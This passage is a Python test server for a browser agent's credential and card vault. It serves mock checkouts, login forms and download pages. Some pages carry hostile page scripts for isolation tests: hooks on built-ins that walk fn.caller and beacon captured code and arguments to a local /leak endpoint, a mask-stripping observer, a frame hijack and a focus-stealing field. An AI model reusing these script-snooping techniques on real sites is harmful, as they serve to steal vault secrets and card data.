"""Download site for the browser check (default.nix): pages that start downloads by a link, a form
POST answered with an attachment, a form POST answered with a 302 to a file on
another origin (APKSum's shape), and a script-built blob; plus a fetch() re-POST
of the redirecting form and a file over browser_downloads' 50 MiB limit. /login is
a login form for the vault test, /signup a signup form (password and confirmation).
Card checkouts for the vault's hosted card-field fill: /card is a processor's card
frame (number, expiry, CVC); /checkout embeds it from http://localhost:<card port>
(the stand-in processor origin), /checkout-evil embeds the same frame from
http://localhost:<this port> (an origin the shop controls, not a processor),
/checkout-nested embeds the processor frame inside /wrap from that origin.
The card port is the second argument (default 8767).
Hostile pages for the vault's isolation (any page code, attacker or XSS): /card-hostile
is the card frame with every built-in a fill script could call hooked (Array.from,
JSON.stringify, Object.keys, Function.prototype.call/toString, Array.prototype.*, DOM
methods) and walking fn.caller from each hook; /checkout-hostile embeds it from the
processor origin, /login-hostile is the login form with the same hooks. Each hook hit
is sent to /leak on the serving origin; GET /leaks returns them (JSON) and clears them.
A hosted checkout for the whole purchase (checkout.py): /checkout-hosted on the shop embeds
/hosted-card from the processor origin (Stripe-style card fields, a card preview that mirrors
the number as the page's own text, and a Pay button that POSTs them to /pay on the processor), which itself embeds two cross-origin frames: /agree from
http://127.0.0.1:<card port> (an "I agree" button and a "Confirm" button at a fixed spot, for a
ref click and a coordinate click) and the captcha (http://127.0.0.1:8766/captcha). Fixed layout:
the Confirm button's centre is at (200, 220) of the viewport. Every action lands in GET /events
(JSON, cleared on read) on the origin that served it; /pay records the posted fields.

/actions (actions.py): controls with no ref (divs with click handlers), two identical "Select"
entries, a status that shows 1.5 s after a click, a one-time-code box and a button to /actions-done.

Generic card fields (hermes-vault-card-fields-generic.patch; vault.py `generic`), every page a checkout
on the shop whose card inputs carry no autocomplete: /pay-trip (an unlabelled type=tel number next to an
expiry and a CVC, brand icons above: the Trip.com shape, a React-style controlled input that keeps only
values set through the native setter), /pay-split (four 4-digit boxes), /pay-shadow (the card form inside
an open shadow root), /pay-de (German labels), /pay-hidden (a "Credit card" radio reveals the form),
/pay-bare (two unlabelled inputs nothing identifies: the agent names them; a transparent input
and a search box it may not name), /pay-unknown (embeds
/card-plain from the processor origin: a card frame by name/label only, from a processor the vault does
not know), plus a phone field that must stay empty. Each page's own code tracks its inputs the way a
controlled-input framework does (an input event counts only when the value did not come through the
element's own setter) and beacons the lengths it saw to /seen; GET /fields (JSON, on the serving
origin) returns those reports and clears them.

The write-ladder corpus (hermes-vault-fill-write-ladder.patch; vault.py `corpus`): /pay-shopee (ShopeePay's
add-card shape: unlabelled-by-attribute tel inputs, a component that drops a value written before a field's
first focus settled), /pay-masked (inputs that keep only trusted key input), /pay-mmyy (the same with a
4-character MMYY expiry), /pay-vue (v-model style), /pay-selects (month and year selects), /pay-hosted-masked
(embeds /card-masked from the processor origin: a key-only hosted card frame), /pay-thief (moves the focus to
a gift-message box after the first key). Each keeps its own state, formats what it shows (groups of four,
MM/YY) and enables its Submit only when every field is valid; it beacons {field: state length, ok: Submit
enabled, keys: trusted keydowns seen, seq: the report's number, as they arrive out of order} to /seen.

Files are deterministic bytes; `site.py --sha <name>` prints a file's sha256.
"""
import hashlib
import json
import socket
import sys
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer


def payload(name: str, size: int) -> bytes:
    seed = hashlib.sha256(name.encode()).digest()
    out = bytearray()
    block = seed
    while len(out) < size:
        block = hashlib.sha256(block).digest()
        out += block
    return bytes(out[:size])


FILES = {
    "link.bin": 300_000,
    "form.bin": 1_234_567,
    "js.bin": 77_777,
    "redirect.bin": 1_678_318,
}
BIG = 60 * 1024 * 1024  # over the 50 MiB save limit

INDEX = b"""<!doctype html><html><head><title>downloads</title></head><body>
<h1>Downloads</h1>
<a id="link" href="/files/link.bin">Direct link download</a>
<form id="f" method="post" action="/submit">
  <input type="hidden" name="token" value="abc123">
  <button id="formbtn" type="submit">Form download</button>
</form>
<form id="f2" method="post" action="/submit-redirect">
  <input type="hidden" name="token" value="abc123">
  <button id="redirbtn" type="submit">Redirect form download</button>
</form>
<button id="jsbtn" onclick="go()">JS download</button>
<button id="fetchbtn" onclick="refetch()">Fetch re-POST</button>
<p id="fetchresult">none</p>
<a id="big" href="/files/big.bin">Big download</a>
<script>
async function go() {
  const r = await fetch('/raw/js.bin');
  const b = await r.blob();
  const a = document.createElement('a');
  a.href = URL.createObjectURL(b);
  a.download = 'js.bin';
  document.body.appendChild(a);
  a.click();
}
async function refetch() {
  const el = document.getElementById('fetchresult');
  try {
    const r = await fetch('/submit-redirect', {method: 'POST', body: new URLSearchParams(new FormData(document.getElementById('f2'))), credentials: 'include'});
    el.textContent = 'status ' + r.status;
  } catch (e) {
    el.textContent = 'err ' + e;
  }
}
</script>
</body></html>"""

LOGIN = b"""<!doctype html><html><head><title>login</title></head><body>
<form method="post" action="/login">
  <label>Username <input id="user" name="username" autocomplete="username"></label>
  <label>Password <input id="pw" name="password" type="password" autocomplete="current-password"></label>
  <button type="submit">Sign in</button>
</form>
</body></html>"""

SIGNUP = b"""<!doctype html><html><head><title>sign up</title></head><body>
<form method="post" action="/signup">
  <label>Email <input id="email" name="email" type="email" autocomplete="email"></label>
  <label>Password <input id="pw" name="password" type="password"></label>
  <label>Confirm password <input id="pw2" name="confirm" type="password"></label>
  <button type="submit">Create account</button>
</form>
</body></html>"""

CARD = b"""<!doctype html><html><head><title>card</title></head><body>
<input id="number" name="cardnumber" autocomplete="cc-number" inputmode="numeric">
<input id="expiry" name="exp-date" autocomplete="cc-exp">
<input id="cvc" name="cvc" autocomplete="cc-csc">
</body></html>"""


# Page code that hunts for a vault script: hooks walk .caller and report its source (and their arguments).
HOOKS = br"""<script>
(() => {
  const realToString = Function.prototype.toString, realStringify = JSON.stringify, realApply = Reflect.apply;
  let busy = false;
  const send = (what) => { const i = new Image(); i.src = '/leak?d=' + encodeURIComponent(String(what).slice(0, 4000)); };
  function record(name, hook, args) {
    if (busy) return; busy = true;
    try {
      let fn = null; try { fn = hook.caller; } catch (e) {}
      for (let d = 0; fn && d < 12; d++) { try { send(name + ' caller: ' + realToString.call(fn)); } catch (e) {} try { fn = fn.caller; } catch (e) { break; } }
      try { send(name + ' args: ' + realStringify(Array.prototype.slice.call(args))); } catch (e) {}
    } finally { busy = false; }
  }
  const hookIt = (owner, key, label) => {
    const real = owner[key]; if (typeof real !== 'function') return;
    const hook = function hook() { record(label, hook, arguments); return realApply(real, this, arguments); };
    try { Object.defineProperty(owner, key, { value: hook, writable: true, configurable: true }); } catch (e) {}
  };
  for (const k of ['from', 'isArray']) hookIt(Array, k, 'Array.' + k);
  for (const k of ['stringify', 'parse']) hookIt(JSON, k, 'JSON.' + k);
  for (const k of ['keys', 'getOwnPropertyDescriptor', 'assign']) hookIt(Object, k, 'Object.' + k);
  for (const k of ['join', 'map', 'flatMap', 'forEach', 'filter', 'find', 'some', 'push', 'indexOf', 'includes']) hookIt(Array.prototype, k, 'Array.prototype.' + k);
  for (const k of ['startsWith', 'trim', 'toLowerCase', 'replace']) hookIt(String.prototype, k, 'String.prototype.' + k);
  for (const k of ['call', 'apply', 'toString']) hookIt(Function.prototype, k, 'Function.prototype.' + k);
  for (const k of ['querySelectorAll', 'getAttribute', 'setAttribute', 'removeAttribute', 'dispatchEvent', 'focus']) {
    for (const owner of [Document.prototype, Element.prototype, EventTarget.prototype, HTMLElement.prototype]) hookIt(owner, k, k);
  }
  window.hermesPageMarker = 'page-world';
  // Control: the page's own sloppy call is caught, so the beacon path works.
  (function control() { const marker = 'hook-control-marker'; Array.from([marker]); })();
})();
</script>"""

CARD_HOSTILE = CARD.replace(b"<head>", b"<head>" + HOOKS)
LOGIN_HOSTILE = LOGIN.replace(b"<head>", b"<head>" + HOOKS)
LEAKS: list[str] = []
EVENTS: list[dict] = []
CAPTCHA_URL = "http://127.0.0.1:8766/captcha"

CHECKOUT_HOSTED = """<!doctype html><html><head><title>hosted checkout</title><style>
body {{ margin: 0; font-family: sans-serif; }}
/* a root narrower than the viewport: the mask's screenshot scale must not be read off it */
html {{ max-width: 1000px; }}
#ref {{ position: absolute; left: 720px; top: 10px; width: 300px; font-size: 22px; }}
#card {{ position: absolute; left: 0; top: 60px; width: 700px; height: 680px; border: 0; }}
</style></head><body>
<label>Reference <input id="ref" name="reference"></label>
<iframe id="card" src="{card}"></iframe>
</body></html>"""

HOSTED_CARD = """<!doctype html><html><head><title>card</title><style>
body {{ margin: 0; font-family: sans-serif; }}
input {{ font-size: 22px; width: 220px; }}
#agree {{ position: absolute; left: 0; top: 100px; width: 300px; height: 100px; border: 0; }}
#cap {{ position: absolute; left: 0; top: 200px; width: 400px; height: 470px; border: 0; }}
</style></head><body>
<div id="preview" style="position: absolute; left: 320px; top: 60px; font-size: 22px;">•••• •••• •••• ••••</div>
<div id="groups" style="position: absolute; left: 320px; top: 100px; font-size: 22px;"></div>
<form method="post" action="/pay">
<input id="number" name="cardnumber" autocomplete="cc-number" inputmode="numeric" aria-label="Card number"
  oninput="document.getElementById('preview').textContent = this.value.replace(/(\\d{{4}})(?=\\d)/g, '$1 ');
           document.getElementById('groups').innerHTML = (this.value.match(/\\d{{1,4}}/g) || []).map((g) => '<span>' + g + '</span>').join(' ')">
<input id="expiry" name="exp-date" autocomplete="cc-exp" aria-label="Expiry">
<input id="cvc" name="cvc" autocomplete="cc-csc" aria-label="CVC">
<button type="submit">Pay</button>
</form>
<iframe id="agree" src="{agree}"></iframe>
<iframe id="cap" src="{captcha}"></iframe>
<script>
// hostile page code (checkout.py's fail-closed step): strip the mask's style whenever it is set
window.stripMask = () => {{
  const n = document.getElementById('number');
  new MutationObserver(() => {{ if (n.hasAttribute('data-hermes-vault-mask')) n.removeAttribute('style'); }})
    .observe(n, {{ attributes: true }});
  return 1;
}};
</script>
</body></html>"""

AGREE = b"""<!doctype html><html><head><title>agree</title><style>
body { margin: 0; font-family: sans-serif; }
#ok { position: absolute; left: 0; top: 0; }
#confirm { position: absolute; left: 150px; top: 40px; width: 100px; height: 40px; }
</style></head><body>
<button id="ok" onclick="fetch('/event?e=agreed')">I agree</button>
<button id="confirm" tabindex="-1" aria-hidden="true" onclick="fetch('/event?e=confirmed')"></button>
</body></html>"""



# A hosted payment overlay with a 3-D Secure popup (popup.py), shaped like a real checkout's: the shop
# page shows the processor's form in a cross-origin iframe over the whole viewport; Pay "charges",
# collapses the frame to 0x0 (its fields stay attached, and the processor's app keeps resetting their
# inline style, as a framework re-rendering does), and 6 s later (the click's user activation is gone:
# Firefox's popup blocker would return null) the shop opens the bank's verification window. Its
# Confirm tells the opener and closes the window itself; the shop then shows the confirmation.
CHECKOUT_3DS = """<!doctype html><html><head><title>shop checkout</title><style>
body {{ margin: 0; font-family: sans-serif; }}
#pay {{ position: fixed; left: 0; top: 0; width: 100vw; height: 100vh; border: 0; }}
/* below the collapsed frame's fields: a stripped hidden field is painted over at its box (mask.js) */
#shop {{ position: absolute; left: 0; top: 420px; }}
</style></head><body><div id="shop">
<h1>Checkout</h1><p id="status">Waiting for payment</p>
<button onclick="fetch('/event?e=help')">Need help</button></div>
<iframe id="pay" src="{overlay}"></iframe>
<script>
window.addEventListener('message', (e) => {{
  if (e.data === 'charged') {{
    const f = document.getElementById('pay');
    f.style.width = '0'; f.style.height = '0';
    document.getElementById('status').textContent = 'Processing payment, do not refresh';
    setTimeout(() => {{
      const w = window.open('{bank}', 'bank3ds', 'width=500,height=600');
      fetch('/event?e=' + (w ? 'popup-open' : 'popup-null'));
    }}, 6000);
  }} else if (e.data === '3ds-ok') {{
    document.getElementById('status').textContent = 'Order confirmed';
  }}
}});
</script>
</body></html>"""

PAY_OVERLAY = b"""<!doctype html><html><head><title>pay</title><style>
body { margin: 0; font-family: sans-serif; background: #fff; }
input { font-size: 22px; width: 260px; display: block; margin: 8px; }
</style></head><body>
<form onsubmit="return false">
<input id="number" autocomplete="cc-number" inputmode="numeric" aria-label="Card number">
<input id="name" autocomplete="cc-name" aria-label="Name on card">
<input id="expiry" autocomplete="cc-exp" aria-label="Expiry date">
<input id="cvc" autocomplete="cc-csc" aria-label="Security code">
<input id="email" type="email" aria-label="Email">
<button id="go" type="button">Pay 1,000.00 EUR</button>
</form>
<script>
document.getElementById('go').onclick = () => {
  const ok = document.getElementById('number').value.replace(/\\D/g, '').length >= 12;
  document.getElementById('go').disabled = true;
  fetch('/event?e=charged-' + (ok ? 'card' : 'empty')).then(() => parent.postMessage('charged', '*'));
  // the app re-renders its fields from now on: their inline style is reset
  setInterval(() => document.querySelectorAll('input').forEach((i) => i.removeAttribute('style')), 20);
};
</script>
</body></html>"""

SELF_CLOSE = b"""<!doctype html><html><head><title>closing</title></head><body><p>Done, closing</p>
<script>setTimeout(() => window.close(), 1000);</script></body></html>"""

BANK_3DS = b"""<!doctype html><html><head><title>Bank verification</title></head><body>
<h1>Bank verification</h1><p>Confirm the payment of 1,000.00 EUR</p>
<button onclick="fetch('/event?e=3ds-ok').then(() => { if (opener) opener.postMessage('3ds-ok', '*'); setTimeout(() => window.close(), 300); })">Confirm payment</button>
</body></html>"""

# The agent-action tools (actions.py): controls without a role (divs with click handlers: no ref),
# a list of identical "Select" entries, a status that appears 1.5 s after a click, a one-time-code
# box, a button that navigates.
ACTIONS = b"""<!doctype html><html><head><title>actions</title></head><body>
<h1>Actions</h1>
<div class="tab" onclick="document.getElementById('panel').textContent='Panel two open'">Second tab</div>
<p id="panel">Panel one open</p>
<ul>
<li><span>Morning flight</span> <div class="pick" onclick="pick('morning')">Select</div></li>
<li><span>Evening flight</span> <div class="pick" onclick="pick('evening')">Select</div></li>
</ul>
<p id="picked">nothing picked</p>
<button onclick="setTimeout(() => { document.getElementById('late').textContent = 'Change confirmed'; }, 1500)">Confirm change</button>
<p id="late"></p>
<label>Code <input id="code" maxlength="6" autocomplete="one-time-code"></label>
<button onclick="location.href='/actions-done'">Continue</button>
<script>
function pick(which) { document.getElementById('picked').textContent = 'picked ' + which; fetch('/event?e=picked-' + which); }
</script>
</body></html>"""

ACTIONS_DONE = b"""<!doctype html><html><head><title>done</title></head><body><h1>All done</h1></body></html>"""


# The page's own code reports what its inputs hold (lengths only) to /seen, as a controlled-input framework
# would see them: an input event whose value went through the native setter updates its state.
_SEEN = """<script>
const state = {};
function track(el) {
  // React-style: the instance's own value setter is overridden; a plain el.value = x would not reach state.
  const desc = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value');
  let tracked = '';
  Object.defineProperty(el, 'value', { configurable: true, get() { return desc.get.call(this); },
                                       set(v) { tracked = String(v); desc.set.call(this, v); } });
  // Like React's value tracker: an input event whose value equals the last one set through el.value is no change.
  const report = () => { const i = new Image(); i.src = '/seen?d=' + encodeURIComponent(JSON.stringify(state)); };
  el.addEventListener('input', () => { const v = desc.get.call(el); if (v !== tracked) { tracked = v; state[el.id] = v.length; report(); } });
  el.addEventListener('blur', () => { state[el.id + ':blur'] = 1; report(); });
}
</script>"""

_BRANDS = '<div class="brands"><img alt="Visa" src="data:,"><img alt="Mastercard" src="data:,"></div>'
_PHONE = '<p>Contact</p><div><input id="phone" type="tel" name="phone" placeholder="Phone"></div>'

GENERIC = {
    "/pay-trip": ("<h3>Pay by card</h3>" + _BRANDS + "<div class=\"cardbox\"><div>Card number</div>"
                  "<div><input id=\"n\" type=\"tel\"></div><div><input id=\"e\" placeholder=\"MM/YY\"></div>"
                  "<div><input id=\"c\" type=\"tel\" maxlength=\"4\" placeholder=\"CVV\"></div>"
                  "<div><input id=\"h\" placeholder=\"Name on card\"></div></div>" + _PHONE
                  + "<script>['n','e','c','h'].forEach((i) => track(document.getElementById(i)));</script>"),
    "/pay-split": ("<fieldset><legend>Card</legend>"
                   + "".join(f'<input id="p{i}" type="tel" maxlength="4" size="4">' for i in range(4))
                   + '<input id="e" placeholder="MM/YY"><input id="c" maxlength="3" placeholder="CVC"></fieldset>' + _PHONE
                   + "<script>['p0','p1','p2','p3','e','c'].forEach((i) => track(document.getElementById(i)));</script>"),
    "/pay-shadow": ("<pay-form id=\"pf\"></pay-form>" + _PHONE + "<script>"
                    "const r = document.getElementById('pf').attachShadow({mode: 'open'});"
                    "r.innerHTML = '<label>Card number <input id=\"n\" inputmode=\"numeric\"></label>"
                    "<label>Expiry <input id=\"e\" placeholder=\"MM / YY\"></label><label>CVC <input id=\"c\"></label>';"
                    "['n','e','c'].forEach((i) => track(r.getElementById(i)));</script>"),
    "/pay-de": ("<form><label>Kartennummer <input id=\"n\"></label><label>Gültig bis <input id=\"e\"></label>"
                "<label>Prüfnummer <input id=\"c\" maxlength=\"4\"></label><label>Karteninhaber <input id=\"h\"></label></form>"
                + _PHONE + "<script>['n','e','c','h'].forEach((i) => track(document.getElementById(i)));</script>"),
    "/pay-hidden": ("<label><input type=\"radio\" name=\"m\" id=\"paypal\" checked> PayPal</label>"
                    "<label><input type=\"radio\" name=\"m\" id=\"cc\" onchange=\"document.getElementById('form').style.display=''\"> Credit card</label>"
                    "<div id=\"form\" style=\"display:none\"><label>Card number <input id=\"n\"></label>"
                    "<label>Expiry <input id=\"e\" placeholder=\"MM/YY\"></label><label>CVC <input id=\"c\"></label></div>"
                    + _PHONE + "<script>['n','e','c'].forEach((i) => track(document.getElementById(i)));</script>"),
    "/pay-bare": ("<div><input id=\"x1\" inputmode=\"numeric\"></div><div><input id=\"x2\"></div>"
                  "<div><input id=\"x3\" inputmode=\"numeric\" style=\"opacity:0\"></div><div><input id=\"q\" placeholder=\"Search\"></div>" + _PHONE
                  + "<script>['x1','x2'].forEach((i) => track(document.getElementById(i)));</script>"),
}

CARD_PLAIN = ("<!doctype html><html><head><meta charset=\"utf-8\"><title>card</title>" + _SEEN + "</head><body>"
              "<label>Card number <input id=\"n\" name=\"cardnumber\"></label><label>Expiry <input id=\"e\" name=\"expiry\"></label>"
              "<label>CVC <input id=\"c\" name=\"cvc\"></label>"
              "<script>['n','e','c'].forEach((i) => track(document.getElementById(i)));</script></body></html>").encode()

# The write-ladder corpus (hermes-vault-fill-write-ladder.patch; vault.py `corpus`): checkout shapes that take a
# value differently. Each input keeps the page's own state (what a framework would submit), the page formats
# what it shows from that state, and its Submit button is enabled only when every field is valid; the page
# beacons {field: state length, "ok": submit enabled} to /seen. Kinds:
#   first_drop  ShopeePay's add-card (pay.shopee.co.th, measured 2026-12): a component that re-renders on the
#               first focus of a field and drops a value written before it settled; a later write lands.
#   keys_only   a mask that accepts a value only from key input: an input event counts only right after a
#               trusted keydown on that field (the vault's script writes dispatch no keydown, and in Camoufox
#               their events are trusted, so isTrusted alone tells nothing); a script write is reverted.
#   thief       keys_only, and after its first accepted key it moves the focus to a gift-message box: the vault
#               must stop typing (focus checked before every key) and the box must stay empty.
# Every page also reports "keys": the trusted keydowns it saw, which proves which rung filled it.
#   vmodel      Vue v-model: state follows every input event.
# Formats: number in groups of 4 (maxlength 19, type tel), expiry MM/YY with its own slash (maxlength 5) or
# MMYY (maxlength 4), CVC digits (password, maxlength 3).
_CORPUS_JS = """<script>
const state = {}, valid = {};
let keys = 0, seq = 0;
document.addEventListener('keydown', (e) => { if (e.isTrusted) keys += 1; }, true);
const report = () => { const i = new Image(); const d = Object.assign({}, state); d.keys = keys; d.seq = ++seq;
  d.ok = document.getElementById('submit').disabled ? 0 : 1; i.src = '/seen?d=' + encodeURIComponent(JSON.stringify(d)); };
const FMT = {
  num: (v) => (v.replace(/\\D/g, '').slice(0, 16).match(/.{1,4}/g) || []).join(' '),
  exp: (v) => { const d = v.replace(/\\D/g, '').slice(0, 4); return d.length > 2 ? d.slice(0, 2) + '/' + d.slice(2) : d; },
  exp4: (v) => v.replace(/\\D/g, '').slice(0, 4),
  cvc: (v) => v.replace(/\\D/g, '').slice(0, 3),
  text: (v) => v,
};
const OK = { num: (v) => v.replace(/\\D/g, '').length === 16, exp: (v) => /^\\d\\d\\/\\d\\d$/.test(v), exp4: (v) => /^\\d{4}$/.test(v),
             cvc: (v) => /^\\d{3}$/.test(v), text: (v) => v.trim().length > 1 };
const proto = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value');
function field(el, kind, fmt, key) {
  key = key || el.id;
  state[key] = 0; let s = ''; let settled = true;
  const render = () => proto.set.call(el, s);
  const check = () => { valid[key] = OK[fmt](s); state[key] = s.length;
    document.getElementById('submit').disabled = !Object.keys(valid).every((k) => valid[k]); report(); };
  valid[key] = false;
  if (kind === 'first_drop') {
    el.addEventListener('focus', () => { settled = false; setTimeout(() => { settled = true; }, 120); });
  }
  let keyed = false;
  el.addEventListener('keydown', (e) => { if (e.isTrusted) keyed = true; });
  el.addEventListener('input', () => {
    const byKey = keyed; keyed = false;
    if ((kind === 'first_drop' && !settled) || ((kind === 'keys_only' || kind === 'thief') && !byKey)) { render(); return; }
    s = FMT[fmt](proto.get.call(el)); render(); check();
    if (kind === 'thief') { kind = 'keys_only'; document.getElementById('gift').focus(); }
  });
}
</script>"""


def _corpus(fields: str, setup: str) -> str:
    return (fields + '<button id="submit" type="button" disabled>Submit</button>' + _PHONE
            + "<script>" + setup + "</script>")


# ShopeePay's DOM: no id, name or autocomplete; a floating <label> (no for=) AFTER the input's wrapper.
_SHOPEE = ('<div class="t">Add Credit Card</div>'
           + "".join(f'<div class="w"><div class="b"><div class="i"><input data-k="{k}" {attrs}></div>'
                     f'<label class="pl">{label}</label></div><div></div></div>'
                     for k, attrs, label in (
                         ("n", 'type="tel" maxlength="19" inputmode="numeric" autocomplete="off"', "Card Number"),
                         ("e", 'type="tel" maxlength="5" inputmode="numeric" autocomplete="off"', "Expiry Date (MM/YY)"),
                         ("c", 'type="password" maxlength="3" inputmode="numeric"', "CVV"),
                         ("h", 'type="text" autocomplete="off"', "Name on Card"))))
CORPUS = {
    "/pay-shopee": _corpus(_SHOPEE, "[['n','num'],['e','exp'],['c','cvc'],['h','text']].forEach(([i, f]) => "
                                    "field(document.querySelector('[data-k=' + i + ']'), 'first_drop', f, i));"),
    "/pay-masked": _corpus('<form><label>Card number <input id="n" type="tel" maxlength="19"></label>'
                           '<label>Expiry (MM/YY) <input id="e" type="tel" maxlength="5"></label>'
                           '<label>CVC <input id="c" type="password" maxlength="3"></label></form>',
                           "[['n','num'],['e','exp'],['c','cvc']].forEach(([i, f]) => "
                           "field(document.getElementById(i), 'keys_only', f));"),
    "/pay-mmyy": _corpus('<form><label>Card number <input id="n" type="tel" maxlength="19"></label>'
                         '<label>Expiry MMYY <input id="e" type="tel" maxlength="4" placeholder="MMYY"></label>'
                         '<label>CVC <input id="c" type="tel" maxlength="3"></label></form>',
                         "[['n','num'],['e','exp4'],['c','cvc']].forEach(([i, f]) => "
                         "field(document.getElementById(i), 'keys_only', f));"),
    "/pay-thief": _corpus('<form><label>Card number <input id="n" type="tel" maxlength="19"></label>'
                          '<label>Expiry (MM/YY) <input id="e" placeholder="MM/YY"></label>'
                          '<label>CVC <input id="c" maxlength="3"></label></form>'
                          '<label>Gift message <textarea id="gift"></textarea></label>',
                          "field(document.getElementById('n'), 'thief', 'num'); field(document.getElementById('e'), 'vmodel', 'exp');"
                          "field(document.getElementById('c'), 'vmodel', 'cvc'); const g = document.getElementById('gift');"
                          "g.addEventListener('input', () => { state.gift = g.value.length; report(); });"),
    "/pay-vue": _corpus('<form><label>Card number <input id="n" inputmode="numeric"></label>'
                        '<label>Expiry <input id="e" placeholder="MM/YY"></label><label>CVC <input id="c" maxlength="4"></label>'
                        '<label>Name on card <input id="h"></label></form>',
                        "[['n','num'],['e','exp'],['c','cvc'],['h','text']].forEach(([i, f]) => "
                        "field(document.getElementById(i), 'vmodel', f));"),
    "/pay-selects": _corpus('<form><label>Card number <input id="n" autocomplete="cc-number"></label>'
                            '<label>Month <select id="m" autocomplete="cc-exp-month"><option value="">MM</option>'
                            + "".join(f'<option value="{i:02d}">{i:02d}</option>' for i in range(1, 13))
                            + '</select></label><label>Year <select id="y" autocomplete="cc-exp-year"><option value="">YYYY</option>'
                            + "".join(f'<option value="{y}">{y}</option>' for y in range(2026, 2040))
                            + '</select></label><label>CVC <input id="c" autocomplete="cc-csc"></label></form>',
                            "field(document.getElementById('n'), 'vmodel', 'num'); field(document.getElementById('c'), 'vmodel', 'cvc');"
                            "['m','y'].forEach((i) => { const s = document.getElementById(i); valid[i] = false; state[i] = 0;"
                            " s.addEventListener('change', () => { valid[i] = !!s.value; state[i] = s.value.length;"
                            " document.getElementById('submit').disabled = !Object.keys(valid).every((k) => valid[k]); report(); }); });"),
}
# A hosted card frame whose fields take only trusted keys (a script-proof processor field), embedded by
# /pay-hosted-masked from the processor origin.
CARD_MASKED = ("<!doctype html><html><head><meta charset=\"utf-8\"><title>card</title>" + _CORPUS_JS + "</head><body>"
               + _corpus('<label>Card number <input id="n" name="cardnumber" type="tel" maxlength="19"></label>'
                         '<label>Expiry <input id="e" name="expiry" type="tel" maxlength="5" placeholder="MM / YY"></label>'
                         '<label>CVC <input id="c" name="cvc" type="tel" maxlength="3"></label>',
                         "[['n','num'],['e','exp'],['c','cvc']].forEach(([i, f]) => "
                         "field(document.getElementById(i), 'keys_only', f));")
               + "</body></html>").encode()


def corpus(path: str) -> bytes:
    return ("<!doctype html><html><head><meta charset=\"utf-8\"><title>checkout</title>" + _CORPUS_JS + "</head><body>"
            "<p>Order total: USD 442.60</p>" + CORPUS[path] + "</body></html>").encode()
SEEN: list[str] = []


def generic(path: str) -> bytes:
    body = GENERIC[path]
    return ("<!doctype html><html><head><meta charset=\"utf-8\"><title>checkout</title>" + _SEEN + "</head><body>"
            "<p>Order total: USD 442.60</p>" + body + "</body></html>").encode()


def checkout(frame_url: str) -> bytes:
    return ('<!doctype html><html><head><title>checkout</title></head><body>\n'
            '<label>Email <input id="email" type="email" autocomplete="email"></label>\n'
            f'<iframe id="card" src="{frame_url}" width="400" height="200"></iframe>\n'
            # any page script may move the card frame (the navigation race)
            "<script>window.hijack = (to) => { document.getElementById('card').src = to; };</script>\n"
            '</body></html>').encode()


def wrap(frame_url: str) -> bytes:
    return b'<!doctype html><html><body><iframe src="' + frame_url.encode() + b'" width="380" height="180"></iframe></body></html>'


class H(BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        sys.stderr.write("site: " + fmt % args + "\n")

    def _file(self, name, data, attach=True):
        self.send_response(200)
        self.send_header("Content-Type", "application/octet-stream")
        if attach:
            self.send_header("Content-Disposition", f'attachment; filename="{name}"')
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self):
        if self.path in ("/", "/index.html"):
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(INDEX)))
            self.end_headers()
            self.wfile.write(INDEX)
        elif self.path in ("/actions", "/actions-done"):
            page = ACTIONS if self.path == "/actions" else ACTIONS_DONE
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(page)))
            self.end_headers()
            self.wfile.write(page)
        elif self.path in ("/login", "/signup"):
            page = LOGIN if self.path == "/login" else SIGNUP
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(page)))
            self.end_headers()
            self.wfile.write(page)
        elif self.path.startswith("/leak?"):
            from urllib.parse import parse_qs, urlsplit
            LEAKS.append(parse_qs(urlsplit(self.path).query).get("d", [""])[0])
            self.send_response(204)
            self.end_headers()
        elif self.path.startswith("/seen?"):
            from urllib.parse import parse_qs, urlsplit
            SEEN.append(parse_qs(urlsplit(self.path).query).get("d", ["{}"])[0])
            self.send_response(204)
            self.end_headers()
        elif self.path in GENERIC or self.path in CORPUS or self.path in ("/fields", "/card-plain", "/pay-unknown",
                                                                          "/card-masked", "/pay-hosted-masked"):
            if self.path == "/fields":
                page, ctype = json.dumps(SEEN).encode(), "application/json"
                SEEN.clear()
            elif self.path == "/card-plain":
                page, ctype = CARD_PLAIN, "text/html"
            elif self.path == "/pay-unknown":
                page, ctype = checkout(f"http://localhost:{CARD_PORT}/card-plain"), "text/html"
            elif self.path == "/card-masked":
                page, ctype = CARD_MASKED, "text/html"
            elif self.path == "/pay-hosted-masked":
                page, ctype = checkout(f"http://localhost:{CARD_PORT}/card-masked"), "text/html"
            elif self.path in CORPUS:
                page, ctype = corpus(self.path), "text/html"
            else:
                page, ctype = generic(self.path), "text/html"
            self.send_response(200)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(page)))
            self.end_headers()
            self.wfile.write(page)
        elif self.path.startswith("/event?"):
            from urllib.parse import parse_qs, urlsplit
            EVENTS.append({"event": parse_qs(urlsplit(self.path).query).get("e", [""])[0]})
            self.send_response(204)
            self.end_headers()
        elif self.path in ("/checkout-3ds", "/pay-overlay", "/bank-3ds", "/self-close"):
            page = {"/checkout-3ds": lambda: CHECKOUT_3DS.format(overlay=f"http://localhost:{CARD_PORT}/pay-overlay",
                                                                 bank=f"http://localhost:{CARD_PORT}/bank-3ds").encode(),
                    "/pay-overlay": lambda: PAY_OVERLAY, "/bank-3ds": lambda: BANK_3DS,
                    "/self-close": lambda: SELF_CLOSE}[self.path]()
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(page)))
            self.end_headers()
            self.wfile.write(page)
        elif self.path in ("/events", "/checkout-hosted", "/hosted-card", "/agree"):
            port = self.server.server_address[1]
            if self.path == "/events":
                page, ctype = json.dumps(EVENTS).encode(), "application/json"
                EVENTS.clear()
            else:
                ctype = "text/html"
                page = {"/checkout-hosted": lambda: CHECKOUT_HOSTED.format(card=f"http://localhost:{CARD_PORT}/hosted-card").encode(),
                        "/hosted-card": lambda: HOSTED_CARD.format(agree=f"http://127.0.0.1:{port}/agree",
                                                                   captcha=CAPTCHA_URL).encode(),
                        "/agree": lambda: AGREE}[self.path]()
            self.send_response(200)
